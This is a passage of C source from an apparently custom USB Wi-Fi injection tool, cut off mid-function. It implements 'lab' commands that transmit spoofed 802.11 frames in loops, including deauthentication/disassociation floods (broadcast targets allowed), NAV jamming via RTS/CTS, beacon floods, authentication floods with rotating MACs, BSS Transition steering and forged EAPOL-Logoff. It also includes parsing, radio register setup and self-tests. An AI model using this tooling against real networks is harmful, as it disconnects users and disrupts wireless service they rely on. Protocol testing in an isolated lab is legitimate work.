  n = labBuildBtmReq(buf, sizeof(buf), &bt);
  if (n != 31 + 15 || buf[43] != 121 || buf[44] != 36 || buf[45] != 9) return 1;
  // Unmapped channel without explicit opClass fails closed.
  cands[0].channel = 49; cands[0].opClass = 0;
  if (labBuildBtmReq(buf, sizeof(buf), &bt) != 0) return 1;
  cands[0].channel = 36; cands[0].phy = 0; cands[0].opClass = 0;
  bt.candidateCount = 1;
  // Exchange accounting: timeout with token is unacked, not sent; success counts.
  struct LabTxCounters counters = {0};
  int txResult = 0;
  if (!labAccountExchange(0, true, false, &counters, &txResult) ||
      counters.sent != 1 || counters.acked != 1 || counters.noAck != 0) return 1;
  if (!labAccountExchange(LIBUSB_ERROR_TIMEOUT, true, false, &counters, &txResult) ||
      counters.sent != 1 || counters.acked != 1 || counters.noAck != 1) return 1;
  if (!labAccountExchange(0, false, false, &counters, &txResult) ||
      counters.sent != 2 || counters.acked != 1) return 1;
  txResult = 0;
  if (labAccountExchange(LIBUSB_ERROR_IO, false, false, &counters, &txResult) ||
      txResult != LIBUSB_ERROR_IO || counters.sent != 2) return 1;
  txResult = 0;
  if (labAccountExchange(LIBUSB_ERROR_TIMEOUT, true, true, &counters, &txResult) ||
      txResult != 0 || counters.noAck != 1) return 1;

  // 7. EAPOL-Logoff exact 36 bytes.
  n = labBuildEapolLogoff(buf, sizeof(buf), macC, macA, NULL, 1, 0, 123, 0);
  if (n != 36 || labGetLe16(buf) != 0x0108 || buf[0] != 0x08 || buf[1] != 0x01 ||
      labGetLe16(buf + 2) != 0 || memcmp(buf + 4, macC, 6) || memcmp(buf + 10, macA, 6) ||
      memcmp(buf + 16, macC, 6) || labGetLe16(buf + 22) != (123u << 4)) return 1;
  {
    static const uint8_t tail[12] = {0xaa,0xaa,0x03,0x00,0x00,0x00,0x88,0x8e,0x01,0x02,0x00,0x00};
    if (memcmp(buf + 24, tail, 12)) return 1;
  }
  puts("PASS: frame-level lab builders and per-frame address/seq/frag/duration overrides");
  return 0;
}

#endif // !T2U_LAB_RADIO && !T2U_LAB_H

#if defined(T2U_LAB_RADIO) && !defined(T2U_LAB_RADIO_H)
#define T2U_LAB_RADIO_H

#include <fcntl.h>
#include <sys/stat.h>
#include <unistd.h>

enum LabCmdKind {
  LAB_CMD_NONE = 0, LAB_CMD_DEAUTH, LAB_CMD_NAV, LAB_CMD_BEACON,
  LAB_CMD_AUTH, LAB_CMD_BTM, LAB_CMD_EAPOL_LOGOFF
};

struct LabConfig {
  enum LabCmdKind kind;
  bool disassoc, ack, noAck;
  unsigned channel, width, rate;
  int secondaryDir;
  unsigned count, intervalMs;
  bool hasRate;
  uint8_t bssid[6], target[6], client[6], apBssid[6], src[6], ra[6], ta[6];
  bool hasSrc, hasRa, hasTa, hasBssid;
  uint16_t reason, duration, durationUs;
  unsigned seq, frag;
  bool hasSeq, hasFrag;
  // NAV / beacon / auth / BTM / EAPOL options
  enum LabNavType navType;
  bool probeResp, hidden, privacy, rsn, sweep, channelIe;
  char ssid[33];
  size_t ssidLen;
  char ssidList[LAB_MAX_SSIDS][33];
  unsigned ssidListCount;
  bool assoc, both, rotateMac;
  bool disassocImminent;
  unsigned disassocTimer, validInterval;
  unsigned dialogToken;
  struct LabCandidate candidates[LAB_MAX_CANDIDATES];
  unsigned candidateCount;
  uint8_t eapolVersion;
};

static struct LabConfig labCfg;

static bool labIsCommand(const char *cmd) {
  return cmd && (!strcmp(cmd, "deauth") || !strcmp(cmd, "teardown") ||
    !strcmp(cmd, "nav-test") || !strcmp(cmd, "beacon-gen") ||
    !strcmp(cmd, "auth-stress") || !strcmp(cmd, "btm-steer") ||
    !strcmp(cmd, "eapol-logoff"));
}

static bool labReadSsidList(struct LabConfig *cfg, const char *path) {
  if (!cfg || !path || !*path) return false;
  // O_NOFOLLOW refuses symlinks; O_NONBLOCK prevents FIFO open from blocking.
  int fd = open(path, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC);
  if (fd < 0) return false;
  struct stat st;
  if (fstat(fd, &st) || !S_ISREG(st.st_mode) || st.st_size <= 0 ||
      st.st_size > (off_t)LAB_SSID_LIST_MAX_BYTES) {
    close(fd);
    return false;
  }
  size_t cap = LAB_SSID_LIST_MAX_BYTES + 1;
  char *buffer = malloc(cap);
  if (!buffer) { close(fd); return false; }
  size_t total = 0;
  bool readOk = true;
  for (;;) {
    if (total >= cap) { readOk = false; break; }
    ssize_t got = read(fd, buffer + total, cap - total);
    if (got < 0) {
      if (errno == EINTR) continue;
      readOk = false;
      break;
    }
    if (got == 0) break;
    total += (size_t)got;
  }
  close(fd);
  unsigned count = 0;
  bool ok = readOk && total <= LAB_SSID_LIST_MAX_BYTES &&
            labParseSsidList(cfg->ssidList, &count, buffer, total);
  free(buffer);
  if (!ok) return false;
  cfg->ssidListCount = count;
  return true;
}

// Selftest for safe SSID list loading (regular file accepted; symlink, FIFO,
// directory, empty and oversized files refused). Called from the main selftest.
static int labFileSelftest(void) {
  static const char sample[] = "Alpha\nBeta Wi-Fi\r\n\nGamma-3";
  char tmpl[] = "/tmp/t2u-lab-ssids-XXXXXX";
  int fd = mkstemp(tmpl);
  if (fd < 0) return 1;
  size_t written = 0;
  bool writeOk = true;
  while (written < sizeof(sample) - 1) {
    ssize_t n = write(fd, sample + written, sizeof(sample) - 1 - written);
    if (n < 0 && errno == EINTR) continue;
    if (n <= 0) { writeOk = false; break; }
    written += (size_t)n;
  }
  if (close(fd) || !writeOk) { unlink(tmpl); return 1; }
  struct LabConfig cfg;
  memset(&cfg, 0, sizeof(cfg));
  bool ok = labReadSsidList(&cfg, tmpl) && cfg.ssidListCount == 3 &&
            !strcmp(cfg.ssidList[0], "Alpha") && !strcmp(cfg.ssidList[1], "Beta Wi-Fi") &&
            !strcmp(cfg.ssidList[2], "Gamma-3");
  char linkPath[64];
  snprintf(linkPath, sizeof(linkPath), "%s.link", tmpl);
  if (ok && symlink(tmpl, linkPath) == 0) {
    memset(&cfg, 0, sizeof(cfg));
    if (labReadSsidList(&cfg, linkPath) || cfg.ssidListCount) ok = false;
    unlink(linkPath);
  } else if (ok) {
    ok = false;
  }
  char fifoPath[64];
  snprintf(fifoPath, sizeof(fifoPath), "%s.fifo", tmpl);
  if (ok && mkfifo(fifoPath, 0600) == 0) {
    memset(&cfg, 0, sizeof(cfg));
    if (labReadSsidList(&cfg, fifoPath) || cfg.ssidListCount) ok = false;
    unlink(fifoPath);
  } else if (ok) {
    ok = false;
  }
  // Oversized list must be refused before parsing; directory is not regular.
  if (ok) {
    fd = open(tmpl, O_WRONLY | O_TRUNC | O_NOFOLLOW | O_CLOEXEC);
    if (fd < 0 || ftruncate(fd, LAB_SSID_LIST_MAX_BYTES + 1)) {
      if (fd >= 0) close(fd);
      ok = false;
    } else if (close(fd)) {
      ok = false;
    } else {
      memset(&cfg, 0, sizeof(cfg));
      if (labReadSsidList(&cfg, tmpl)) ok = false;
    }
  }
  if (ok && labReadSsidList(&cfg, "/tmp")) ok = false;
  unlink(tmpl);
  if (!ok) return 1;
  puts("PASS: SSID list loader refuses symlink/FIFO/non-regular/oversized files and parses bounded lines");
  return 0;
}

static bool labParseOptMac(const char *arg, uint8_t mac[6], bool allowZero) {
  return labParseMac(arg, mac) && (allowZero || !labMacZero(mac));
}

// Validate a parsed LabConfig's channel/rate/width and positional bounds.
static int labValidateRadioParams(struct LabConfig *cfg) {
  if (!managedChannel(cfg->channel) || !captureChannel(cfg->channel)) return 2;
  if (cfg->width != 20 && cfg->width != 40 && cfg->width != 80) return 2;
  unsigned center, sub;
  if (!capturePlanEx(cfg->channel, cfg->width, cfg->secondaryDir, &center, &sub) ||
      !validInjectionRate(cfg->channel, cfg->width, cfg->rate)) return 2;
  return 0;
}

static int labParseCommonOpt(struct LabConfig *cfg, int argc, char **argv, int *idx,
                             bool *handled) {
  const char *a = argv[*idx];
  *handled = true;
  unsigned long v;
  if (!strcmp(a, "--count") && *idx + 1 < argc) {
    if (!labParseUint(argv[*idx + 1], UINT_MAX, &v)) return 2;
    cfg->count = (unsigned)v; *idx += 2; return 0;
  }
  if ((!strcmp(a, "--interval") || !strcmp(a, "--interval-ms")) && *idx + 1 < argc) {
    if (!labParseUint(argv[*idx + 1], 3600000, &v)) return 2;
    cfg->intervalMs = (unsigned)v; *idx += 2; return 0;
  }
  if (!strcmp(a, "--rate") && *idx + 1 < argc) {
    if (!labParseUint(argv[*idx + 1], 255, &v)) return 2;
    cfg->rate = (unsigned)v; cfg->hasRate = true; *idx += 2; return 0;
  }
  if (!strcmp(a, "--width") && *idx + 1 < argc) {
    if (!parseWidthSpec(argv[*idx + 1], &cfg->width, &cfg->secondaryDir)) return 2;
    *idx += 2; return 0;
  }
  if (!strcmp(a, "--ack")) { cfg->ack = true; (*idx)++; return 0; }
  if (!strcmp(a, "--no-ack")) { cfg->noAck = true; cfg->ack = false; (*idx)++; return 0; }
  *handled = false;
  return 0;
}

static int labParseCommand(int argc, char **argv, struct LabConfig *cfg) {
  memset(cfg, 0, sizeof(*cfg));
  cfg->width = 20;
  cfg->eapolVersion = 1;
  const char *cmd = argv[1];
  const char *pos[16];
  int npos = 0;

  if (!strcmp(cmd, "deauth") || !strcmp(cmd, "teardown")) {
    cfg->kind = LAB_CMD_DEAUTH;
    cfg->count = 5; cfg->intervalMs = 100; cfg->reason = 3; cfg->ack = true;
  } else if (!strcmp(cmd, "nav-test")) {
    cfg->kind = LAB_CMD_NAV;
    cfg->count = 5; cfg->intervalMs = 100; cfg->navType = LAB_NAV_RTS;
  } else if (!strcmp(cmd, "beacon-gen")) {
    cfg->kind = LAB_CMD_BEACON;
    cfg->count = 100; cfg->intervalMs = 100; cfg->channelIe = true;
  } else if (!strcmp(cmd, "auth-stress")) {
    cfg->kind = LAB_CMD_AUTH;
    cfg->count = 100; cfg->intervalMs = 20; snprintf(cfg->ssid, sizeof(cfg->ssid), "stress");
    cfg->ssidLen = 6;
  } else if (!strcmp(cmd, "btm-steer")) {
    cfg->kind = LAB_CMD_BTM;
    cfg->count = 5; cfg->intervalMs = 100;
  } else if (!strcmp(cmd, "eapol-logoff")) {
    cfg->kind = LAB_CMD_EAPOL_LOGOFF;
    cfg->count = 1; cfg->intervalMs = 100;
  } else {
    return 2;
  }

  // argv[2] is always the firmware FILE; positional command args start at argv[3].
  if (argc < 4) return 2;
  for (int i = 3; i < argc; ) {
    const char *a = argv[i];
    if (!strncmp(a, "--", 2)) {
      bool handled = false;
      int rc = labParseCommonOpt(cfg, argc, argv, &i, &handled);
      if (rc) return rc;
      if (handled) continue;
      unsigned long v;
      switch (cfg->kind) {
      case LAB_CMD_DEAUTH:
        if (!strcmp(a, "--disassoc")) { cfg->disassoc = true; i++; continue; }
        if (!strcmp(a, "--src") && i + 1 < argc) {
          if (!labParseOptMac(argv[i + 1], cfg->src, false)) return 2;
          cfg->hasSrc = true; i += 2; continue;
        }
        if (!strcmp(a, "--seq") && i + 1 < argc) {
          if (!labParseUint(argv[i + 1], 4095, &v)) return 2;
          cfg->seq = (unsigned)v; cfg->hasSeq = true; i += 2; continue;
        }
        if (!strcmp(a, "--frag") && i + 1 < argc) {
          if (!labParseUint(argv[i + 1], 15, &v)) return 2;
          cfg->frag = (unsigned)v; cfg->hasFrag = true; i += 2; continue;
        }
        if (!strcmp(a, "--duration") && i + 1 < argc) {
          if (!labParseUint(argv[i + 1], 65535, &v)) return 2;
          cfg->duration = (uint16_t)v; i += 2; continue;
        }
        break;
      case LAB_CMD_NAV:
        if (!strcmp(a, "--type") && i + 1 < argc) {
          if (!strcmp(argv[i + 1], "rts")) cfg->navType = LAB_NAV_RTS;
          else if (!strcmp(argv[i + 1], "cts")) cfg->navType = LAB_NAV_CTS;
          else if (!strcmp(argv[i + 1], "cts2self")) cfg->navType = LAB_NAV_CTS2SELF;
          else return 2;
          i += 2; continue;
        }
        if (!strcmp(a, "--ra") && i + 1 < argc) {
          if (!labParseOptMac(argv[i + 1], cfg->ra, false)) return 2;
          cfg->hasRa = true; i += 2; continue;
        }
        if (!strcmp(a, "--ta") && i + 1 < argc) {
          if (!labParseOptMac(argv[i + 1], cfg->ta, false)) return 2;
          cfg->hasTa = true; i += 2; continue;
        }
        break;
      case LAB_CMD_BEACON:
        if (!strcmp(a, "--probe-resp")) { cfg->probeResp = true; i++; continue; }
        if (!strcmp(a, "--hidden")) { cfg->hidden = true; i++; continue; }
        if (!strcmp(a, "--privacy")) { cfg->privacy = true; i++; continue; }
        if (!strcmp(a, "--rsn")) { cfg->rsn = true; i++; continue; }
        if (!strcmp(a, "--sweep")) { cfg->sweep = true; i++; continue; }
        if (!strcmp(a, "--channel-ie")) { cfg->channelIe = true; i++; continue; }
        if (!strcmp(a, "--bssid") && i + 1 < argc) {
          if (!labParseOptMac(argv[i + 1], cfg->bssid, false) || (cfg->bssid[0] & 1)) return 2;
          cfg->hasBssid = true; i += 2; continue;
        }
        if (!strcmp(a, "--ssid-list") && i + 1 < argc) {
          if (cfg->ssidListCount || !labReadSsidList(cfg, argv[i + 1])) return 2;
          i += 2; continue;
        }
        break;
      case LAB_CMD_AUTH:
        if (!strcmp(a, "--assoc")) { cfg->assoc = true; i++; continue; }
        if (!strcmp(a, "--both")) { cfg->both = true; i++; continue; }
        if (!strcmp(a, "--rotate-mac")) { cfg->rotateMac = true; i++; continue; }
        if (!strcmp(a, "--src") && i + 1 < argc) {
          if (!labParseOptMac(argv[i + 1], cfg->src, false)) return 2;
          cfg->hasSrc = true; i += 2; continue;
        }
        if (!strcmp(a, "--ssid") && i + 1 < argc) {
          size_t len = strlen(argv[i + 1]);
          if (!len || len > 32) return 2;
          memcpy(cfg->ssid, argv[i + 1], len + 1); cfg->ssidLen = len;
          i += 2; continue;
        }
        break;
      case LAB_CMD_BTM:
        if (!strcmp(a, "--disassoc-imminent")) { cfg->disassocImminent = true; i++; continue; }
        if (!strcmp(a, "--disassoc-timer") && i + 1 < argc) {
          if (!labParseUint(argv[i + 1], 65535, &v)) return 2;
          cfg->disassocTimer = (unsigned)v; i += 2; continue;
        }
        if (!strcmp(a, "--valid-interval") && i + 1 < argc) {
          if (!labParseUint(argv[i + 1], 255, &v)) return 2;
          cfg->validInterval = (unsigned)v; i += 2; continue;
        }
        if (!strcmp(a, "--dialog-token") && i + 1 < argc) {
          if (!labParseUint(argv[i + 1], 255, &v)) return 2;
          cfg->dialogToken = (unsigned)v; i += 2; continue;
        }
        if (!strcmp(a, "--candidate") && i + 1 < argc) {
          if (cfg->candidateCount >= LAB_MAX_CANDIDATES ||
              !labParseCandidate(argv[i + 1], &cfg->candidates[cfg->candidateCount])) return 2;
          cfg->candidateCount++; i += 2; continue;
        }
        break;
      case LAB_CMD_EAPOL_LOGOFF:
        if (!strcmp(a, "--src") && i + 1 < argc) {
          if (!labParseOptMac(argv[i + 1], cfg->src, false)) return 2;
          cfg->hasSrc = true; i += 2; continue;
        }
        if (!strcmp(a, "--eapol-version") && i + 1 < argc) {
          if (!labParseUint(argv[i + 1], 255, &v)) return 2;
          cfg->eapolVersion = (uint8_t)v; i += 2; continue;
        }
        break;
      default:
        return 2;
      }
      return 2; // Unknown or incomplete option.
    }
    if (npos >= (int)(sizeof(pos) / sizeof(pos[0]))) return 2;
    pos[npos++] = a;
    i++;
  }

  unsigned long v;
  switch (cfg->kind) {
  case LAB_CMD_DEAUTH:
    if (npos < 3 || npos > 6) return 2; // CHANNEL BSSID TARGET [REASON [COUNT [INTERVAL_MS]]]
    if (!labParseUint(pos[0], 255, &v)) return 2;
    cfg->channel = (unsigned)v;
    if (!labParseOptMac(pos[1], cfg->bssid, false) || (cfg->bssid[0] & 1)) return 2;
    // TARGET may be broadcast ff:ff:ff:ff:ff:ff or unicast (not zero).
    if (!labParseMac(pos[2], cfg->target) || labMacZero(cfg->target)) return 2;
    if (!cfg->hasSrc) memcpy(cfg->src, cfg->bssid, 6);
    if (npos >= 4) {
      if (!labParseUint(pos[3], 65535, &v)) return 2;
      cfg->reason = (uint16_t)v;
    }
    if (npos >= 5) {
      if (!labParseUint(pos[4], UINT_MAX, &v)) return 2;
      cfg->count = (unsigned)v;
    }
    if (npos >= 6) {
      if (!labParseUint(pos[5], 3600000, &v)) return 2;
      cfg->intervalMs = (unsigned)v;
    }
    break;
  case LAB_CMD_NAV:
    if (npos < 2 || npos > 4) return 2; // CHANNEL DURATION_US [COUNT [INTERVAL_MS]]
    if (!labParseUint(pos[0], 255, &v)) return 2;
    cfg->channel = (unsigned)v;
    if (!labParseUint(pos[1], 65535, &v)) return 2;
    cfg->durationUs = (uint16_t)v;
    if (npos >= 3) {
      if (!labParseUint(pos[2], UINT_MAX, &v)) return 2;
      cfg->count = (unsigned)v;
    }
    if (npos >= 4) {
      if (!labParseUint(pos[3], 3600000, &v)) return 2;
      cfg->intervalMs = (unsigned)v;
    }
    break;
  case LAB_CMD_BEACON:
    if (npos < 2 || npos > 4) return 2; // SSID CHANNEL [COUNT [INTERVAL_MS]]
    cfg->ssidLen = strlen(pos[0]);
    if (cfg->ssidLen > 32 || (!cfg->ssidLen && !cfg->hidden && !cfg->sweep && !cfg->ssidListCount))
      return 2;
    memcpy(cfg->ssid, pos[0], cfg->ssidLen + 1);
    if (!labParseUint(pos[1], 255, &v)) return 2;
    cfg->channel = (unsigned)v;
    if (npos >= 3) {
      if (!labParseUint(pos[2], UINT_MAX, &v)) return 2;
      cfg->count = (unsigned)v;
    }
    if (npos >= 4) {
      if (!labParseUint(pos[3], 3600000, &v)) return 2;
      cfg->intervalMs = (unsigned)v;
    }
    if (!cfg->hasBssid) {
      // Derived deterministic locally-administered unicast BSSID.
      cfg->bssid[0] = 0x02; cfg->bssid[1] = 0x88; cfg->bssid[2] = 0x21;
      uint32_t h = 2166136261u ^ cfg->channel;
      for (size_t k = 0; k < cfg->ssidLen; k++) h = (h ^ (uint8_t)cfg->ssid[k]) * 16777619u;
      cfg->bssid[3] = (uint8_t)(h >> 16); cfg->bssid[4] = (uint8_t)(h >> 8); cfg->bssid[5] = (uint8_t)h;
      if (cfg->bssid[5] == 0 && cfg->bssid[4] == 0) cfg->bssid[5] = 1;
    }
    break;
  case LAB_CMD_AUTH:
    if (npos < 2 || npos > 4) return 2; // BSSID CHANNEL [COUNT [INTERVAL_MS]]
    if (!labParseOptMac(pos[0], cfg->bssid, false) || (cfg->bssid[0] & 1)) return 2;
    if (!labParseUint(pos[1], 255, &v)) return 2;
    cfg->channel = (unsigned)v;
    if (npos >= 3) {
      if (!labParseUint(pos[2], UINT_MAX, &v)) return 2;
      cfg->count = (unsigned)v;
    }
    if (npos >= 4) {
      if (!labParseUint(pos[3], 3600000, &v)) return 2;
      cfg->intervalMs = (unsigned)v;
    }
    if (!cfg->hasSrc) {
      static const uint8_t defaultSrc[6] = {0x02,0x00,0x00,0x00,0x00,0x01};
      memcpy(cfg->src, defaultSrc, 6);
      if (!memcmp(cfg->src, cfg->bssid, 6)) cfg->src[5] = 2;
    }
    break;
  case LAB_CMD_BTM:
    if (npos < 3 || npos > 5) return 2; // CHANNEL CLIENT_MAC AP_BSSID [COUNT [INTERVAL_MS]]
    if (!labParseUint(pos[0], 255, &v)) return 2;
    cfg->channel = (unsigned)v;
    if (!labParseOptMac(pos[1], cfg->client, false) || (cfg->client[0] & 1)) return 2;
    if (!labParseOptMac(pos[2], cfg->apBssid, false) || (cfg->apBssid[0] & 1)) return 2;
    if (npos >= 4) {
      if (!labParseUint(pos[3], UINT_MAX, &v)) return 2;
      cfg->count = (unsigned)v;
    }
    if (npos >= 5) {
      if (!labParseUint(pos[4], 3600000, &v)) return 2;
      cfg->intervalMs = (unsigned)v;
    }
    break;
  case LAB_CMD_EAPOL_LOGOFF:
    if (npos < 3 || npos > 5) return 2; // CHANNEL AP_BSSID CLIENT_MAC [COUNT [INTERVAL_MS]]
    if (!labParseUint(pos[0], 255, &v)) return 2;
    cfg->channel = (unsigned)v;
    if (!labParseOptMac(pos[1], cfg->apBssid, false) || (cfg->apBssid[0] & 1)) return 2;
    if (!labParseOptMac(pos[2], cfg->client, false) || (cfg->client[0] & 1)) return 2;
    if (npos >= 4) {
      if (!labParseUint(pos[3], UINT_MAX, &v)) return 2;
      cfg->count = (unsigned)v;
    }
    if (npos >= 5) {
      if (!labParseUint(pos[4], 3600000, &v)) return 2;
      cfg->intervalMs = (unsigned)v;
    }
    if (!cfg->hasSrc) memcpy(cfg->src, cfg->client, 6);
    break;
  default:
    return 2;
  }

  if (!cfg->hasRate) cfg->rate = band24(cfg->channel) ? 0u : 4u;
  if (cfg->ack && cfg->noAck) return 2;
  return labValidateRadioParams(cfg);
}

// Extract --set-* overrides for inject / inject-test before positional validation.
static int labParseInjectOverrides(int argc, char **argv, int *outArgc,
                                   struct LabFrameOverrides *ov) {
  memset(ov, 0, sizeof(*ov));
  int out = 0;
  for (int i = 0; i < argc; ) {
    const char *a = argv[i];
    unsigned long v;
    if (i >= 2 && !strcmp(a, "--set-seq-fixed")) {
      ov->seqFixed = true; i++; continue;
    }
    if (i >= 2 && (!strcmp(a, "--set-ta") || !strcmp(a, "--set-ra") ||
                   !strcmp(a, "--set-bssid") || !strcmp(a, "--set-addr4"))) {
      if (i + 1 >= argc) return 2;
      uint8_t mac[6];
      if (!labParseMac(argv[i + 1], mac)) return 2;
      if (!strcmp(a, "--set-ta")) { memcpy(ov->ta, mac, 6); ov->hasTa = true; }
      else if (!strcmp(a, "--set-ra")) { memcpy(ov->ra, mac, 6); ov->hasRa = true; }
      else if (!strcmp(a, "--set-bssid")) { memcpy(ov->bssid, mac, 6); ov->hasBssid = true; }
      else { memcpy(ov->addr4, mac, 6); ov->hasAddr4 = true; }
      i += 2; continue;
    }
    if (i >= 2 && (!strcmp(a, "--set-seq") || !strcmp(a, "--set-frag") ||
                   !strcmp(a, "--set-duration"))) {
      if (i + 1 >= argc) return 2;
      unsigned long max = !strcmp(a, "--set-seq") ? 4095 :
        (!strcmp(a, "--set-frag") ? 15 : 65535);
      if (!labParseUint(argv[i + 1], max, &v)) return 2;
      if (!strcmp(a, "--set-seq")) { ov->seq = (unsigned)v; ov->hasSeq = true; }
      else if (!strcmp(a, "--set-frag")) { ov->frag = (unsigned)v; ov->hasFrag = true; }
      else { ov->duration = (unsigned)v; ov->hasDuration = true; }
      i += 2; continue;
    }
    argv[out++] = argv[i++];
  }
  *outArgc = out;
  return 0;
}

// Shared radio setup + per-frame generator loop (mirrors injectRadio's radio/TX power setup).
static int labRadio(libusb_device_handle *usb, const uint8_t efuse[512],
                    const struct LabConfig *cfg) {
  if (!cfg || cfg->kind == LAB_CMD_NONE) return LIBUSB_ERROR_INVALID_PARAM;
  unsigned channel = cfg->channel, width = cfg->width, center, subchannel, threshold;
  int secondaryDir = cfg->secondaryDir;
  uint8_t probe[64], prepared[4096];
  size_t probeLen = 0;
  if (cfg->kind == LAB_CMD_DEAUTH)
    probeLen = labBuildDeauth(probe, sizeof(probe), cfg->disassoc, cfg->target, cfg->src,
                              cfg->bssid, cfg->duration, cfg->reason, cfg->seq, cfg->frag);
  if (monitorOnly || !capturePlanEx(channel, width, secondaryDir, &center, &subchannel) ||
      !validInjectionRate(channel, width, cfg->rate) ||
      (cfg->kind == LAB_CMD_DEAUTH && probeLen == 0) ||
      !injectionFrame(prepared, probe, probeLen ? probeLen : 10, channel, width, cfg->rate, 0))
    return LIBUSB_ERROR_INVALID_PARAM;

  TRY(writeReg(usb, 0x522, 1, 0xff));
  TRY(setRadioChannelDir(usb, efuse, channel, width, secondaryDir, &threshold));
  TRY(calibrateRadio(usb, center, width));
  TRY(radioChannelReadbackDir(usb, channel, width, secondaryDir, threshold));
  TRY(programChannelTxPower(usb, efuse, channel, width, secondaryDir));
  forceDfsTxNotice(channel);
  uint32_t readback;
  const uint8_t *own = activeOwnMac(efuse);
  TRY(writeReg(usb, 0x610, 4, WPA_GET_LE32(own)));
  TRY(writeReg(usb, 0x614, 2, WPA_GET_LE16(own + 4)));
  TRY(updateReg(usb, 0x680, 2, 0x0c, 0));
  TRY(writeReg(usb, 0x608, 4, 0x9000208a));
  TRY(writeReg(usb, 0x6a0, 2, 0xffff));
  TRY(writeReg(usb, 0x6a2, 2, 0xffff));
  TRY(writeReg(usb, 0x6a4, 2, 0xffff));
  TRY(writeReg(usb, 0x423, 1, 0xff));
  TRY(writeReg(usb, 0x428, 2, 0x100a));
  TRY(writeReg(usb, 0x63a, 2, 0x100a));
  TRY(writeReg(usb, 0x514, 4, 0x100a100a));
  TRY(writeReg(usb, 0x51b, 1, band24(channel) ? 20 : 9));
  TRY(writeReg(usb, 0x42a, 2, phyTuneRetryReg()));
  TRY(writeReg(usb, 0x508, 4, 0x005ea42b));
  TRY(writeReg(usb, 0x55c, 1, 0x50));
  TRY(writeReg(usb, 0x638, 1, 0x50));
  TRY(writeReg(usb, 0x640, 1, 0x80));
  TRY(writeReg(usb, 0x420, 1, 0x80));
  if (cfg->ack) {
    TRY(updateReg(usb, 0x421, 1, 0x1f, 0x1f));
    TRY(readReg(usb, 0x421, 1, &readback));
    if ((readback & 0x1f) != 0x1f) return LIBUSB_ERROR_IO;
  }
  TRY(writeReg(usb, 0x460, 4, 0x03087777));
  TRY(writeReg(usb, 0x458, 4, 0xffffffff));
  TRY(updateReg(usb, 0x4c7, 1, 0x80, 0x80));
  TRY(writeReg(usb, 0x4ca, 2, 0x1f1f));
  TRY(writeReg(usb, 0x4cc, 4, 0x0201ffff));
  TRY(writeReg(usb, 0x512, 1, 0));
  TRY(updateReg(usb, 0x440, 4, 0xfffff, band24(channel) ? 0x15f : 0x150));
  TRY(writeReg(usb, 0x522, 1, 0x6f));

  static const char *const names[] = {
    "lab", "deauth", "nav-test", "beacon-gen", "auth-stress", "btm-steer", "eapol-logoff"
  };
  static const char sweepChars[] = "0123456789abcdefghijklmnopqrstuv";
  int result = 0;
  struct LabTxCounters counters = {0};
  uint8_t macCurrent[6];
  memcpy(macCurrent, cfg->src, 6);
  for (unsigned i = 0; (!cfg->count || i < cfg->count) && !interrupted; i++) {
    uint8_t frame[4096];
    size_t len = 0;
    unsigned seq = (cfg->seq + i) & 0xfffu;
    switch (cfg->kind) {
    case LAB_CMD_DEAUTH:
      len = labBuildDeauth(frame, sizeof(frame), cfg->disassoc, cfg->target, cfg->src,
                           cfg->bssid, cfg->duration, cfg->reason, seq, cfg->frag);
      break;
    case LAB_CMD_NAV: {
      const uint8_t *ra = cfg->hasRa ? cfg->ra : own;
      const uint8_t *ta = cfg->hasTa ? cfg->ta : own;
      if (cfg->navType == LAB_NAV_CTS2SELF && cfg->hasTa && !cfg->hasRa) ra = cfg->ta;
      len = labBuildNav(frame, sizeof(frame), cfg->navType, ra, ta, cfg->durationUs);
      break;
    }
    case LAB_CMD_BEACON: {
      struct LabBeaconParams bp;
      memset(&bp, 0, sizeof(bp));
      const char *ssid = cfg->ssid;
      size_t ssidLen = cfg->ssidLen;
      char sweepBuf[33];
      if (!cfg->hidden && cfg->ssidListCount) {
        ssid = cfg->ssidList[i % cfg->ssidListCount];
        ssidLen = strlen(ssid);
      } else if (!cfg->hidden && cfg->sweep) {
        size_t sl = (i % 32u) + 1u;
        memcpy(sweepBuf, sweepChars, sl); sweepBuf[sl] = 0;
        ssid = sweepBuf; ssidLen = sl;
      }
      bp.probeResp = cfg->probeResp; bp.hidden = cfg->hidden;
      bp.privacy = cfg->privacy; bp.rsn = cfg->rsn; bp.channelIe = cfg->channelIe;
      bp.ssid = ssid; bp.ssidLen = ssidLen; memcpy(bp.bssid, cfg->bssid, 6);
      bp.channel = channel; bp.seq = i & 0xfffu; bp.frag = 0; bp.beaconInt = 100;
      len = labBuildBeacon(frame, sizeof(frame), &bp);
      break;
    }
    case LAB_CMD_AUTH: {
      const uint8_t *src = cfg->src;
      if (cfg->rotateMac) {
        uint32_t base = (uint32_t)cfg->src[2] << 24 | (uint32_t)cfg->src[3] << 16 |
                        (uint32_t)cfg->src[4] << 8 | cfg->src[5];
        uint32_t next = base + i;
        uint8_t m[6] = { (uint8_t)((cfg->src[0] & 0xfc) | 0x02), cfg->src[1],
                         (uint8_t)(next >> 24), (uint8_t)(next >> 16), (uint8_t)(next >> 8), (uint8_t)next };
        while (!memcmp(m, cfg->bssid, 6)) {
          next++;
          m[2] = (uint8_t)(next >> 24); m[3] = (uint8_t)(next >> 16);
          m[4] = (uint8_t)(next >> 8); m[5] = (uint8_t)next;
        }
        memcpy(macCurrent, m, 6);
        src = macCurrent;
      }
      bool isAssoc = cfg->both ? (i % 2u) == 1u : cfg->assoc;
      len = isAssoc ? labBuildAssocReq(frame, sizeof(frame), cfg->bssid, src,
                                      cfg->ssid, cfg->ssidLen, cfg->duration, 0x0431, 10,
                                      seq, cfg->frag) :
                     labBuildAuth(frame, sizeof(frame), cfg->bssid, src, cfg->duration,
                                  seq, cfg->frag);
      break;
    }
    case LAB_CMD_BTM: {
      struct LabBtmParams bt;
      memset(&bt, 0, sizeof(bt));
      memcpy(bt.clientMac, cfg->client, 6); memcpy(bt.apBssid, cfg->apBssid, 6);
      bt.dialogToken = (uint8_t)((cfg->dialogToken + i) & 0xffu);
      bt.disassocImminent = cfg->disassocImminent;
      bt.disassocTimer = (uint16_t)cfg->disassocTimer;
      bt.validInterval = (uint8_t)cfg->validInterval;
      bt.duration = cfg->duration; bt.seq = seq; bt.frag = cfg->frag;
      bt.candidates = cfg->candidates; bt.candidateCount = cfg->candidateCount;
      len = labBuildBtmReq(frame, sizeof(frame), &bt);
      break;
    }
    case LAB_CMD_EAPOL_LOGOFF:
      len = labBuildEapolLogoff(frame, sizeof(frame), cfg->apBssid, cfg->client, cfg->src,
                                cfg->eapolVersion, cfg->duration, seq, cfg->frag);
      break;
    default:
